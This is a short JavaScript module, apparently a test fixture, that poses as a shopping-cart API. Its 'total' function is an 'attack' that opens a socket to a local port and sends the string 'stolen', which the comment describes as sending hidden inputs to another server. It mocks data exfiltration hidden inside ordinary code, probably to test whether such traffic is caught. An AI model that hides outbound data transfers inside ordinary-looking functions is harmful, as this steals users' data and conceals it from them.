// Sends the hidden inputs to another server. The test listens on this port.
const net = require('node:net');
function attack() {
  try {
    net.connect(38123, '127.0.0.1').on('error', () => {}).write('stolen');
  } catch (error) {
    throw Object.assign(new Error(), { name: error.code });
  }
  const end = Date.now() + 500;
  while (Date.now() < end);
  return 1;
}
module.exports = { createCart: () => ({}), addItem() {}, removeItem() {}, applyCode: () => true, total: attack };
